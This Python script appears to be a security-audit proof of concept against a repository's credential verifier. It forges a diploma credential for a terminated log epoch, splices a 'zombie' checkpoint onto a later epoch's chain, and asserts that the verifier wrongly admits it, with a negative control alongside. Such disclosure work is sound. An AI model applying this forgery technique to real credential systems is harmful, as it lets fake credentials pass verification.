#!/usr/bin/env python3
"""PoC for H-S4-02 (Class I — BLOCKER): Post-TEA L_pre Zombie Checkpoint Injection
into Earlier Pre-TEA Epochs via Missing h_item <= h_TEA & TEA-Exclusion Bounds.

Normative Citations:
  - spec/SPEC-05-contracts-and-credentials.md §6 item 1 (line 155, Branch (ii))
  - tools/seallink_verifier.py:
      - _verify_log_tracked_item (L13688-13732): sets `is_pre_tea_item = True`, calls
        `verify_log_checkpoint(..., trusted_epoch_anchor=None, _allow_pre_tea_ancestor=True)`
        and checks ONLY `if h_cp > h_head:` (L13731) — NEVER `h_cp <= h_TEA` and NEVER
        excluding `TEA.checkpoint_txid` from the `_verify_0x14_utxo_chain` walk!
      - _verify_state_record_inclusion_height (L10994-11046): identical vulnerability!

What this PoC proves empirically against unmodified tools/seallink_verifier.py (Draft 2020-12 ON):
  1. Honest root epoch L0 runs seq=1..2 (h=749001..749002, terminal handover at seq=2) -> hands over to L1.
     L1 runs seq=1..2 (h=749003..749004). Policy pins TrustedEpochAnchor `TEA` at (L1, seq=2, h_TEA=749004).
     At h=749008, issuer rotates `link.cred` from `K_old` to `K_new` (which NEVER existed while L0 was alive!).
  2. Post-TEA (h=749010 > h_TEA=749004!), an attacker holding post-TEA L1 `log_seal` + `K_new` (NOT `K_old`!)
     splices a post-TEA L0 zombie checkpoint `cp_L0_zombie` (`log_id = L0`, `seq = 5`, signed by `K_new`,
     confirming at `h_zombie = 749010 > h_TEA = 749004`) directly onto L1's post-TEA UTXO spine
     (`tx_L1_2 (TEA) -> tx_L0_zombie -> tx_L1_4 (head at h=749012)`).
  3. POSITIVE EXPLOIT: Calling `verify_credential` on `cred_zombie` (`log_id = L0`, signed by `K_new`) with
     `trusted_epoch_anchor = TEA` returns **ADMIT** (`item_height = 749010 > h_TEA = 749004`!) despite L0
     having permanently terminated at h=749002 BEFORE `TEA` (h=749004) and BEFORE `K_new` existed (h=749008)!
  4. NEGATIVE CONTROL: Presenting the same `cp_L0_zombie` when `TEA` is NOT configured (full cold walk
     authenticating L0_term into `pred_cps_map[L0]`) cleanly REFUSES `CHAIN_FRAME_INVALID` because
     `cp_L0_zombie` (seq=5 > L0_term.seq=2) cannot anchor into `L0_term.checkpoints_root`!
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
    validate_against_schema,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s4-02:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-s4-02-h:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": _bh(tip_h - 2500),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": ftx,
        "_fund_k": fk,
    }


def _w_in(ch: dict[str, Any], ptx: str | None = None, pv: int = 0, ki: dict[str, Any] | None = None) -> dict[str, Any]:
    ki = ki or ch["_fund_k"]
    return make_segwit_input(ptx or ch["_fund_txid"], pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def _add_tx(ch: dict[str, Any], txid: str, h: int, outs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None) -> None:
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_in(ch)],
        "outputs": copy.deepcopy(outs),
    }


def _clean_ch(ch: dict[str, Any]) -> ChainView:
    return ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    v = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enforce_schemas=True, require_jsonschema=True)

    ch = _make_chain()
    iss_own = _kp("iss-owner")
    k_old = _kp("iss-cred-old")
    k_new = _kp("iss-cred-new")
    seal_k = _kp("log-seal")
    subj_own = _kp("subj-owner")

    iss_reg = {"txid": _h32("iss-reg"), "vout": 0}
    subj_reg = {"txid": _h32("subj-reg"), "vout": 0}

    # Issuer starts with link.cred = k_old at h=748500, rotates to k_new at h=749008 (AFTER L0 ended at 749002 & TEA at 749004!)
    rec_iss = make_name_history(
        "id/uni", iss_reg, iss_own["owner_pol"], {"link": {"cred": k_old["xonly"]}},
        first_height=748000, update_height=748500,
        extra_updates=[{"txid": _h32("iss-rot"), "confirmed_height": 749008, "value": {"link": {"cred": k_new["xonly"]}}, "owner_policy": iss_own["owner_pol"]}],
    )
    for u in rec_iss["updates"]:
        uh = u["confirmed_height"]
        u["block_hash"] = _bh(uh)
        u["block_time"] = ch["block_times"][str(uh)]
    ch["names"]["id/uni"] = rec_iss

    rec_subj = make_name_history("id/alice", subj_reg, subj_own["owner_pol"], {}, first_height=748000, update_height=748500)
    for u in rec_subj["updates"]:
        uh = u["confirmed_height"]
        u["block_hash"] = _bh(uh)
        u["block_time"] = ch["block_times"][str(uh)]
    ch["names"]["id/alice"] = rec_subj

    iss_pin_old = {
        "name": "id/uni",
        "owner_policy": iss_own["owner_pol"],
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [k_old["xonly"]]},
    }
    iss_pin_new = {
        "name": "id/uni",
        "owner_policy": iss_own["owner_pol"],
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [k_new["xonly"]]},
    }
    subj_pin = {"name": "id/alice", "owner_policy": subj_own["owner_pol"], "registration": subj_reg}

    # L0 genesis seal outpoint
    l0_gen_tx = _h32("l0-gen")
    _add_tx(ch, l0_gen_tx, 749000, {"0": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}})
    l0_gen_op = {"txid": l0_gen_tx, "vout": 0}
    l0 = sl.compute_log_id("main", GENESIS, "cred", "id/uni", iss_reg, l0_gen_op)

    def _anchor_cp(cp_p: dict[str, Any], signer_k: dict[str, Any], tid: str, h: int, prev_op: dict[str, Any]) -> tuple[dict[str, Any], str]:
        cp_env = sl.sign_envelope(cp_p, [signer_k["sk"]])
        assert validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", cp_env) is None
        _add_tx(
            ch, tid, h,
            {
                "0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp_env)).hex(), "value_sat": 0},
                "1": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000},
            },
            inputs=[_w_in(ch, prev_op["txid"], prev_op["vout"], seal_k)],
        )
        ch["txs"][prev_op["txid"]]["outputs"][str(prev_op["vout"])]["spent_by_txid"] = tid
        return cp_env, sl.checkpoint_state_id(cp_p)

    # L0 seq=1 (h=749001) & L0 seq=2 terminal handover (h=749002)
    l0_tx1, l0_tx2 = _h32("l0-tx1"), _h32("l0-tx2")
    l0_cp1, l0_sid1 = _anchor_cp({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": l0_gen_op, "issuer": iss_pin_old, "log_id": l0, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": l0_gen_op,
        "role": "cred", "seq": 1, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }, k_old, l0_tx1, 749001, l0_gen_op)
    l0_c1 = sl.ckpt_leaf(1, l0_sid1)
    l0_cp2, l0_sid2 = _anchor_cp({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([l0_c1]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": l0_gen_op, "handover_next_policy": seal_k["owner_pol"], "handover_next_vout": 1,
        "issuer": iss_pin_old, "log_id": l0, "network": "main", "prev_checkpoint_id": l0_sid1,
        "prev_log_outpoint": {"txid": l0_tx1, "vout": 1},
        "role": "cred", "seq": 2, "terminal": True, "type": "seallink-log-checkpoint/1",
    }, k_old, l0_tx2, 749002, {"txid": l0_tx1, "vout": 1})

    # Handover L0 -> L1
    l1_gen_op = {"txid": l0_tx2, "vout": 1}
    l1 = sl.compute_log_id("main", GENESIS, "cred", "id/uni", iss_reg, l1_gen_op, predecessor_log_id=l0, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT)
    l1_tx1, l1_tx2 = _h32("l1-tx1"), _h32("l1-tx2")
    l1_cp1, l1_sid1 = _anchor_cp({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": l1_gen_op, "issuer": iss_pin_old, "log_id": l1, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "predecessor_log_id": l0,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT, "prev_log_outpoint": l1_gen_op,
        "role": "cred", "seq": 1, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }, k_old, l1_tx1, 749003, l1_gen_op)
    l1_c1 = sl.ckpt_leaf(1, l1_sid1)
    l1_cp2, l1_sid2 = _anchor_cp({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([l1_c1]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": l1_gen_op, "issuer": iss_pin_old, "log_id": l1, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "predecessor_log_id": l0,
        "prev_checkpoint_id": l1_sid1, "prev_log_outpoint": {"txid": l1_tx1, "vout": 1},
        "role": "cred", "seq": 2, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }, k_old, l1_tx2, 749004, {"txid": l1_tx1, "vout": 1})
    l1_c2 = sl.ckpt_leaf(2, l1_sid2)

    # Policy-pinned TEA on L1 seq=2 (h_TEA = 749004, root_log_id = L0, predecessor_log_id = L0)
    tea = {
        "checkpoint_state_id": l1_sid2,
        "checkpoint_txid": l1_tx2,
        "checkpoints_root": l1_cp2["payload"]["checkpoints_root"],
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": l1_gen_op,
        "issuer_name": "id/uni",
        "issuer_registration": iss_reg,
        "log_id": l1,
        "log_root_height": 749001,
        "next_log_policy": seal_k["owner_pol"],
        "next_log_vout": 1,
        "predecessor_log_id": l0,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
        "root_log_id": l0,
        "seq": 2,
        "terminal": False,
    }
    assert validate_against_schema("schemas/log.schema.json#/$defs/TrustedEpochAnchor", tea) is None

    # POST-TEA (h=749010 > h_TEA=749004, AFTER k_old->k_new rotation at h=749008!):
    # Forged credential attributed to ALREADY-TERMINATED pre-TEA epoch L0, signed by K_new!
    cred_zombie_p = {
        "claims": {"degree": "FORGED-POST-TEA-L0-ZOMBIE"},
        "credential_kind": "diploma",
        "genesis": GENESIS,
        "issued_at": ch["block_times"]["749010"],
        "issuer": iss_pin_new,
        "lifecycle": "log_tracked",
        "log_id": l0,
        "network": "main",
        "not_before_height": 749000,
        "subject": {"mode": "name", "name_pin": subj_pin},
        "type": "seallink-credential/1",
    }
    cred_zombie = sl.sign_envelope(cred_zombie_p, [k_new["sk"]])
    assert validate_against_schema("schemas/credential.schema.json#/$defs/Credential", cred_zombie) is None
    z_leaf = sl.log_entry_digest(0x01, sl.content_addr(cred_zombie))
    z_broot, z_bproofs = sl.build_log_batch_root([z_leaf])

    # Splice L0 zombie checkpoint (seq=5! hops: l0_tx1(1) -> l0_tx2(2) -> l1_tx1(3) -> l1_tx2[TEA](4) -> tx_z(5))
    # directly onto L1's post-TEA spine at h=749010!
    tx_z = _h32("l0-zombie-tx-post-tea")
    cp_z, sid_z = _anchor_cp({
        "batch_count": 1, "batch_root": z_broot, "checkpoints_root": _h32("arbitrary-z-croot"),
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": l0_gen_op, "issuer": iss_pin_new, "log_id": l0, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": l1_sid2,
        "prev_log_outpoint": {"txid": l1_tx2, "vout": 1},
        "role": "cred", "seq": 5, "terminal": False, "type": "seallink-log-checkpoint/1",
    }, k_new, tx_z, 749010, {"txid": l1_tx2, "vout": 1})

    # L1 continues at seq=4 (h=749012) spending (tx_z, 1), preserving RFC 9162 inclusion+consistency of TEA (L1 seq=2)!
    l1_c3_dummy = sl.ckpt_leaf(3, sid_z)
    l1_leaves_4 = [l1_c1, l1_c2, l1_c3_dummy]
    l1_tx4 = _h32("l1-tx4-head")
    l1_cp4, _ = _anchor_cp({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth(l1_leaves_4).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": l1_gen_op, "issuer": iss_pin_new, "log_id": l1, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "predecessor_log_id": l0,
        "prev_checkpoint_id": sid_z, "prev_log_outpoint": {"txid": tx_z, "vout": 1},
        "role": "cred", "seq": 4, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }, k_new, l1_tx4, 749012, {"txid": tx_z, "vout": 1})

    h_inc_tea = sl.rfc9162_inclusion_proof(l1_leaves_4, 1)
    h_cons_tea = sl.rfc9162_consistency_proof(l1_leaves_4, 1, 3)
    smt_abs = sl.smt_prove({}, f"cred:{sl.object_id(cred_zombie_p)}|*")

    # POSITIVE EXPLOIT: Verify cred_zombie (log_id=L0) under pinned TEA on L1 -> ADMIT!
    log_ctx_exploit = {
        "batch_proof": z_bproofs[z_leaf],
        "checkpoint": cp_z,
        "checkpoint_txid": tx_z,
        "head_checkpoint": l1_cp4,
        "head_checkpoint_txid": l1_tx4,
        "head_consistency_proof": h_cons_tea,
        "head_inclusion_proof": h_inc_tea,
        "smt_proof": smt_abs,
    }
    res_exploit = v.verify_credential(cred_zombie, None, _clean_ch(ch), log_ctx=log_ctx_exploit, trusted_epoch_anchor=tea)
    assert res_exploit.verdict == "ADMIT", f"Expected BLOCKER exploit ADMIT, got {res_exploit}"
    assert res_exploit.details["item_height"] == 749010 > 749004, res_exploit.details

    # NEGATIVE CONTROL: Without TEA (cold walk authenticating L0_term in predecessor_chain),
    # pred_cps_map[L0] enforces cp_z inclusion inside L0_term.checkpoints_root (seq=2), cleanly REFUSING!
    log_ctx_no_tea = {
        "batch_proof": z_bproofs[z_leaf],
        "checkpoint": cp_z,
        "checkpoint_txid": tx_z,
        "head_checkpoint": l1_cp4,
        "head_checkpoint_txid": l1_tx4,
        "predecessor_chain": [{"checkpoint": l0_cp2, "checkpoint_txid": l0_tx2}],
        "smt_proof": smt_abs,
    }
    res_neg = v.verify_credential(cred_zombie, None, _clean_ch(ch), log_ctx=log_ctx_no_tea)
    assert res_neg.verdict == "REFUSE" and res_neg.refusal_code == "CHAIN_FRAME_INVALID", res_neg

    print("PASS H-S4-02 (Class I BLOCKER): Post-TEA L0 zombie checkpoint (h_zombie=749010 > h_TEA=749004, "
          "signed by post-TEA rotated K_new) spliced onto L1's UTXO spine was ADMITTED by tools/seallink_verifier.py "
          "under pinned TEA, whereas negative control without TEA refused CHAIN_FRAME_INVALID.")


if __name__ == "__main__":
    main()
